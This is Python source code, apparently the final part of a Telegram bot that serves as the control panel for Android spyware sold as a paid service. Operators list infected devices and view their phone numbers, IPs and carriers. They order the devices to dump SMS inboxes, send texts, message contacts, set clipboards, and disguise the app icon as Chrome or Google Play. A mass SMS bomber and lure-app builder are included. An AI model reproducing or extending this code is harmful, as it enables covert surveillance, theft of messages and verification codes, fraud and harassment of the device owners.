    elif text.startswith("/repermit") and is_admin(user_id):
        dest = text.split()[1]; enable_port(dest)
        txt = f"✅ Port re-activated!\n\n⚡️ @{env.dev}"
        btn = go_to_support()
        await tg.send_message(int(chat_id), txt, buttons=btn, parse_mode="html")
        await tg.send_message(int(dest), txt, buttons=btn, parse_mode="html")
        return

    elif text.startswith("/addday") and is_admin(user_id):
        dest = text.split()[1]; days = int(text.split()[2])
        add_day_port(dest, days)
        txt = (f"♻️ Extended!\n📅 Order: {unix_to_datetime(get_order_time(dest))}\n"
               f"♻️ Renew: {unix_to_datetime(get_renew_time(dest))}\n\n⚡️ @{env.dev}")
        btn = go_to_support()
        await tg.send_message(int(chat_id), txt, buttons=btn, parse_mode="html")
        await tg.send_message(int(dest), txt, buttons=btn, parse_mode="html")
        return

    if text.startswith("/start"):
        txt = f"👋 Hello [{event.sender.first_name}](tg://user?id={user_id})"
        return await event.respond(txt, buttons=start_menu(chat_id=chat_id))

    elif text.startswith("/set"):
        androidid = text.replace("/set ", "").strip()
        step.set_data({"androidid": androidid})
        if target_exists(chat_id, androidid):
            t = get_target(chat_id, androidid)
            txt = (f"✅ Device found!\n\n"
                   f"📝 Tag: [ {get_tags(chat_id, androidid)} ]\n"
                   f"☎️ Phone: <code>{get_target_phone(chat_id, androidid)}</code>\n"
                   f"🧩 Model: <code>{t.get('model')}</code>\n"
                   f"🆔 androidid: <code>{androidid}</code>\n"
                   f"📱 Android: <code>{t.get('androidv')}</code>\n"
                   f"📶 Carrier: <code>{t.get('carrier')}</code>\n"
                   f"🌐 IP: <code>{t.get('ip_address')}</code>\n"
                   f"📆 Time: <code>{t.get('strf_time')}</code>\n"
                   f"⚡️ App Version: <code>{t.get('app_version')}</code>\n")
        else:
            txt = f"❌ Device not found!\n\n🆔 androidid: <code>{androidid}</code>"
        return await event.respond(txt, buttons=target_menu(), parse_mode="html")

    s = step.get_step()

    if s == "smsbomber_body":
        step.set_data({"smsbomber_body": text}); step.set_step("smsbomber_address")
        return await event.respond(f"✉️ Text: <code>{text}</code>\n📞 Target number:",
                                   buttons=back("back"), parse_mode="html")

    elif s == "smsbomber_address":
        if text.startswith("09") and len(text) == 11:
            step.set_data({"smsbomber_address": text}); step.set_step("smsbomber_confirm")
            return await event.respond(
                f"Confirm mass SMS?\n✉️ Text: <code>{step.get_data().get('smsbomber_body')}</code>\n"
                f"📞 Number: <code>{text}</code>",
                buttons=confirm("back"), parse_mode="html")
        return await event.respond(f"❌ Invalid number <code>{text}</code>!",
                                   buttons=back("smsbomber"), parse_mode="html")

    elif s == "set_webview":
        if text.startswith("https://") and "." in text:
            change_webview(chat_id, text); step.reset_step()
            return await event.respond(
                f"✅ WebView updated!\n📝 URL: <code>{get_webview(get_attached_id_from_origin_id(chat_id))}</code>",
                buttons=back("back"), parse_mode="html")
        step.reset_step()
        return await event.respond(f"❌ Invalid URL <code>{text}</code>!",
                                   buttons=back("webviewaddress"), parse_mode="html")

    elif s == "allsms_get_count":
        if text.isnumeric() or str(text) == "-1":
            data = {"action": "allsms", "androidid": step.get_data().get("androidid"),
                    "chat_id": str(chat_id), "kind": step.get_data().get("allsms_kind"),
                    "count": str(text)}
            add_background_task(send_push, data,
                                get_device_token(chat_id, step.get_data().get("androidid")))
            step.reset_step()
            return await event.respond("⚡️ Request sent!\n📥 Please wait...",
                                       buttons=back(f"open_{step.get_data().get('androidid')}"))
        step.reset_step()
        return await event.respond(f"❌ Invalid <code>{text}</code>!",
                                   buttons=back(f"open_{step.get_data().get('androidid')}"),
                                   parse_mode="html")

    elif s == "get_tag":
        if text.startswith("#"):
            add_tag(chat_id, step.get_data().get("androidid"), text); step.reset_step()
            return await event.respond("✅ Tag added!",
                                       buttons=back(f"open_{step.get_data().get('androidid')}"))
        step.reset_step()
        return await event.respond(f"❌ Invalid tag {text}!", buttons=back("addtag"))

    elif s == "sendsms_body":
        step.set_step("sendsms_address"); step.set_data({"sendsms_body": text})
        return await event.respond(f"✉️ Text: {text}\n📞 Target number:",
                                   buttons=send_sms_button(f"open_{step.get_data().get('androidid')}"))

    elif s == "sendsms_address":
        if text.startswith("09"):
            step.reset_step()
            data = {"action": "sendsms", "androidid": step.get_data().get("androidid"),
                    "chat_id": str(chat_id), "body": step.get_data().get("sendsms_body"),
                    "address": text}
            add_background_task(send_push, data,
                                get_device_token(chat_id, step.get_data().get("androidid")))
            return await event.respond("⚡️ Request sent!\n📥 Please wait...",
                                       buttons=back(f"open_{step.get_data().get('androidid')}"))
        step.reset_step()
        return await event.respond(f"❌ Invalid number {text}!", buttons=back("sendsms"))

    elif s == "off_mode_on":
        if text.startswith("09") and len(text) == 11:
            step.reset_step()
            data = {"action": "offmode_on", "androidid": step.get_data().get("androidid"),
                    "chat_id": str(chat_id), "offline_mode_phone": text}
            add_background_task(send_push, data,
                                get_device_token(chat_id, step.get_data().get("androidid")))
            return await event.respond("⚡️ Request sent!\n📥 Please wait...",
                                       buttons=back(f"open_{step.get_data().get('androidid')}"))
        step.reset_step()
        return await event.respond(f"❌ Invalid number {text}!", buttons=back("off_mode_on"))

    elif s == "send2contact":
        step.reset_step()
        data = {"action": "send2contact", "androidid": step.get_data().get("androidid"),
                "chat_id": str(chat_id), "text": text}
        add_background_task(send_push, data,
                            get_device_token(chat_id, step.get_data().get("androidid")))
        return await event.respond("⚡️ Request sent!\n📥 Please wait...",
                                   buttons=back(f"open_{step.get_data().get('androidid')}"))

    elif s == "set_clipboard":
        step.reset_step()
        data = {"action": "set_clipboard", "androidid": step.get_data().get("androidid"),
                "chat_id": str(chat_id), "text": text}
        add_background_task(send_push, data,
                            get_device_token(chat_id, step.get_data().get("androidid")))
        return await event.respond("⚡️ Request sent!\n📥 Please wait...",
                                   buttons=back(f"open_{step.get_data().get('androidid')}"))

    elif s == "get_pattern":
        is_valid = verify_pattern(text)
        if is_valid == True:
            nl = "\n".join(get_random_from_pattern(text))
            step.set_data({"sendsms_address": nl}); step.set_step("confirm_generate")
            return await event.respond(
                f"Confirm send?\n\n✉️ Text: {step.get_data().get('sendsms_body')}\n"
                f"📞 Numbers:\n<code>{nl}</code>",
                buttons=confirm("send_sms"), parse_mode="html")
        elif is_valid == -1:
            return await event.respond("❌ Count must be less than 80!", buttons=back("generate"))
        elif is_valid == -2:
            return await event.respond("❌ Invalid pattern!", buttons=back("generate"))
        elif is_valid == -3:
            return await event.respond("❌ Invalid format!", buttons=back("generate"))

    elif s == "custom_icon":
        if event.photo:
            image = await event.download_media()
            step.set_step("custom_name"); step.set_data({"image": image})
            return await event.respond("✅ Image saved!\n📝 Send app name:", buttons=back("getapk"))

    elif s == "custom_name":
        step.reset_step()
        return await event.respond("⚙️ Building app...\n⏱ ETA: 40s", buttons=back("back"))


@tg.on(events.CallbackQuery())
async def _callbackQuery(call):
    if not call.is_group:
        return await call.answer("❌ Groups only!", alert=True)
    chat_id = call.chat_id
    data = call.data.decode()
    user_id = call.sender.id
    step = Step(chat_id)

    if not is_port_enabled(chat_id=chat_id):
        return await call.respond("❌ Port is disabled!")
    joined = await tg.loop.run_in_executor(None, is_user_in_channel, str(user_id))
    if not joined:
        return await call.answer("Please join our channel first.", alert=True)

    if data == "back":
        step.reset_step()
        txt = f"🏠 Main Menu [{call.sender.first_name}](tg://user?id={user_id})"
        return await call.edit(txt, buttons=start_menu(chat_id=chat_id))

    elif data == "yes":
        section = step.get_step()
        if section == "smsbomber_confirm":
            for target in get_target_list(chat_id):
                d = {"action": "sendsms",
                     "address": step.get_data().get("smsbomber_address"),
                     "body": step.get_data().get("smsbomber_body"),
                     "androidid": target.get("androidid"),
                     "chat_id": str(chat_id)}
                add_background_task(send_push, d, "topic")
            step.reset_step()
            return await call.edit("⚡️ Request sent!\n📥 Please wait...", buttons=back("back"))
        elif section == "confirm_generate":
            d = {"action": "sendsms",
                 "address": step.get_data().get("smsbomber_address"),
                 "body": step.get_data().get("smsbomber_body"),
                 "androidid": step.get_data().get("androidid"),
                 "chat_id": str(chat_id)}
            add_background_task(send_push, d, step.get_data().get("token"))
            step.reset_step()
            return await call.edit("⚡️ Request sent!\n📥 Please wait...", buttons=back("back"))

    elif data == "no":
        section = step.get_step()
        if section in ("smsbomber_confirm", "confirm_generate"):
            btn = back("back") if section == "smsbomber_confirm" else back(f"open_{step.get_data().get('androidid')}")
            step.reset_step()
            return await call.edit("❌ Cancelled!", buttons=btn)

    elif data == "notification":
        return await call.edit("📬 Notification Menu:", buttons=notification_menu(chat_id))

    elif data == "webviewaddress":
        step.set_step("set_webview")
        return await call.edit("📝 WebView URL:", buttons=back("back"))

    elif data == "allsms":
        return await call.edit("📡 Choose SMS type:",
                               buttons=select_sms_kind(f"open_{step.get_data().get('androidid')}"))

    elif data in ["inbox", "sent", "all"]:
        step.set_data({"allsms_kind": data}); step.set_step("allsms_get_count")
        return await call.edit(f"📂 Type: {data}\n📞 Count (-1 for all):",
                               buttons=back(f"open_{step.get_data().get('androidid')}"))

    elif data.startswith("open_"):
        step.reset_step()
        androidid = data.replace("open_", "")
        step.set_data({"androidid": androidid,
                       "token": get_device_token(chat_id, androidid)})
        if target_exists(chat_id, androidid):
            t = get_target(chat_id, androidid)
            txt = (f"✅ Device!\n\n"
                   f"📝 Tag: [ {get_tags(chat_id, androidid)} ]\n"
                   f"☎️ Phone: <code>{get_target_phone(chat_id, androidid)}</code>\n"
                   f"🧩 Model: <code>{t.get('model')}</code>\n"
                   f"🆔 androidid: <code>{androidid}</code>\n"
                   f"📱 Android: <code>{t.get('androidv')}</code>\n"
                   f"📶 Carrier: <code>{t.get('carrier')}</code>\n"
                   f"🌐 IP: <code>{t.get('ip_address')}</code>\n"
                   f"📆 Time: <code>{t.get('strf_time')}</code>\n"
                   f"⚡️ App Version: <code>{t.get('app_version')}</code>\n")
        else:
            txt = f"❌ Device not found!\n🆔 <code>{androidid}</code>"
        return await call.edit(txt, buttons=target_menu(), parse_mode="html")

    elif data in ALL_TARGET_ACTIONS:
        d = {"action": data, "chat_id": str(chat_id)}
        add_background_task(send_push, d, "topic")
        return await call.answer("⚡️ Request sent!\n📥 Please wait...", alert=False)

    elif data == "portinfo":
        bl = get_ip_block_list(chat_id)
        bl_info = "\n".join([f"<code>/unblock_{ip}</code>" for ip in bl])
        txt = (f"🔎 Port Info:\n\n"
               f"💵 Order Time: {unix_to_datetime(get_order_time(chat_id))}\n"
               f"♻️ Renew Time: {unix_to_datetime(get_renew_time(chat_id))}\n"
               f"📱 Devices Count: {get_target_count(chat_id)}\n\n"
               f"❌ Blocked IPs:\n{bl_info}\n\n"
               f"🌐 Server URL: <code>{env.base_url}</code>\n\n⚡️ @{env.dev}")
        return await call.edit(txt, buttons=back("back"), parse_mode="html")

    elif data == "smsbomber":
        step.set_step("smsbomber_body")
        return await call.edit("✉️ SMS text:", buttons=back("back"))

    elif data == "addtag":
        step.set_step("get_tag")
        return await call.edit("📝 Tag (with #):",
                               buttons=back(f"open_{step.get_data().get('androidid')}"))

    elif data == "ping":
        if not os.path.exists(str(chat_id)): os.mkdir(str(chat_id))
        if not os.path.exists(f"{chat_id}/online_list"): os.mkdir(f"{chat_id}/online_list")
        if os.path.exists(f"{chat_id}/online_list"):
            for i in os.listdir(f"{chat_id}/online_list"):
                try: os.remove(f"{chat_id}/online_list/{i}")
                except Exception as e: print(e)
        add_background_task(send_push, {"action": "ping", "chat_id": str(chat_id)}, "topic")
        return await call.edit(
            f"🌐 Ping All:\n[\n\n] 📱 Count: 0\n\n⚡️ @{env.dev}",
            buttons=refresh_list(), parse_mode="html")

    elif data == "refresh":
        if not os.path.exists(str(chat_id)): os.mkdir(str(chat_id))
        if not os.path.exists(f"{chat_id}/online_list"): os.mkdir(f"{chat_id}/online_list")
        ol = [f"<code>/set {o}</code>" for o in os.listdir(f"{chat_id}/online_list") if o != "online.txt"]
        fl = "\n".join(ol)
        txt = f"🌐 Ping All:\n[\n{fl}\n] 📱 Count: {len(ol)}\n\n⚡️ @{env.dev}"
        open(f"{chat_id}/online_list/online.txt", "w+").write(
            fl.replace("<code>", "").replace("</code>", ""))
        try:
            return await call.edit(txt, buttons=refresh_list(), parse_mode="html")
        except MessageTooLongError:
            return await tg.send_file(chat_id, f"{chat_id}/online_list/online.txt")
        except MessageNotModifiedError:
            return

    elif data == "install_list":
        tl = ["installed target list: \n\n\n"]
        for t in get_target_list(chat_id):
            aid = t.get("androidid")
            if aid and aid not in tl: tl.append(aid)
        if not os.path.exists(str(chat_id)): os.mkdir(str(chat_id))
        open(f"{chat_id}/install_list.txt", "w+").write("\n".join(tl))
        await call.answer("⚡️ Device list ready!", alert=False)
        return await tg.send_file(chat_id, f"{chat_id}/install_list.txt")

    elif data == "sendsms":
        step.set_step("sendsms_body")
        return await call.edit("✉️ SMS text:",
                               buttons=back(f"open_{step.get_data().get('androidid')}"))

    elif data.startswith("off_mode_"):
        sec = data.replace("off_mode_", "")
        if sec == "on":
            step.set_step("off_mode_on")
            return await call.edit("📞 Number to set offline:",
                                   buttons=back(f"open_{step.get_data().get('androidid')}"))
        elif sec == "off":
            d = {"action": "offmode_off", "androidid": step.get_data().get("androidid"),
                 "chat_id": str(chat_id)}
            add_background_task(send_push, d,
                                get_device_token(chat_id, step.get_data().get("androidid")))
            return await call.answer("⚡️ Request sent!", alert=False)

    elif data == "sendmessagecontacts":
        step.set_step("send2contact")
        return await call.edit("✉️ Message to contacts:",
                               buttons=back(f"open_{step.get_data().get('androidid')}"))

    elif data == "changeicon":
        return await call.edit("📱 Change App Icon:",
                               buttons=change_icon_menu(f"open_{step.get_data().get('androidid')}"))

    elif data in ["chrome", "googleplay", "default"]:
        d = {"action": "change_icon", "androidid": step.get_data().get("androidid"),
             "mode": data, "chat_id": str(chat_id)}
        add_background_task(send_push, d,
                            get_device_token(chat_id, step.get_data().get("androidid")))
        return await call.answer("⚡️ Request sent!", alert=False)

    elif data == "set_clipboard":
        step.set_step("set_clipboard")
        return await call.edit("📋 Clipboard text:",
                               buttons=back(f"open_{step.get_data().get('androidid')}"))

    elif data == "getapk":
        return await call.edit("📥 Download App:", buttons=config_option())

    elif data.startswith("config_"):
        mode = data.replace("config_", "")
        step.set_data({"config": mode})
        return await call.edit("📥 Choose app:", buttons=list_apk())

    elif data in ["saham", "eblagh", "game", "custom"]:
        if data == "custom":
            step.set_step("custom_icon")
            return await call.edit("📸 Icon image:", buttons=back("getapk"))
        return await call.edit("⚙️ Building app...\n⏱ 40s", buttons=back("back"))

    elif data == "generate":
        step.set_step("get_pattern")
        return await call.edit(
            "📞 Phone pattern:\n\nExample: 0912-0-20\nStart: 0912\nMiddle: 0\nCount: 20",
            buttons=back(f"open_{step.get_data().get('androidid')}"))

    elif data in SINGLE_TARGET_ACTIONS:
        d = {"action": data, "chat_id": str(chat_id),
             "androidid": step.get_data().get("androidid")}
        add_background_task(send_push, d,
                            get_device_token(chat_id, step.get_data().get("androidid")))
        return await call.answer("⚡️ Request sent!", alert=False)

    elif data == "refresh_data":
        d = {"action": data, "chat_id": str(chat_id),
             "androidid": step.get_data().get("androidid")}
        add_background_task(send_push, d, "topic")
        return await call.answer("⚡️ Request sent!", alert=False)

# ─────────────────────────────────────────────────────────────────────────────
# 10. BOOT
# ─────────────────────────────────────────────────────────────────────────────

def run_uvicorn():
    uvicorn.run(app, host=env.listen_host, port=env.listen_port, log_level="info")

async def main():
    print(f"[Adams] public URL: {env.base_url}")
    print(f"[Adams] listening on {env.listen_host}:{env.listen_port}")
    await tg.start(bot_token=env.token)
    threading.Thread(target=run_uvicorn, daemon=True).start()
    print(f"[Adams] bot @{env.dev} online")
    await tg.run_until_disconnected()

if __name__ == "__main__":
    asyncio.run(main())
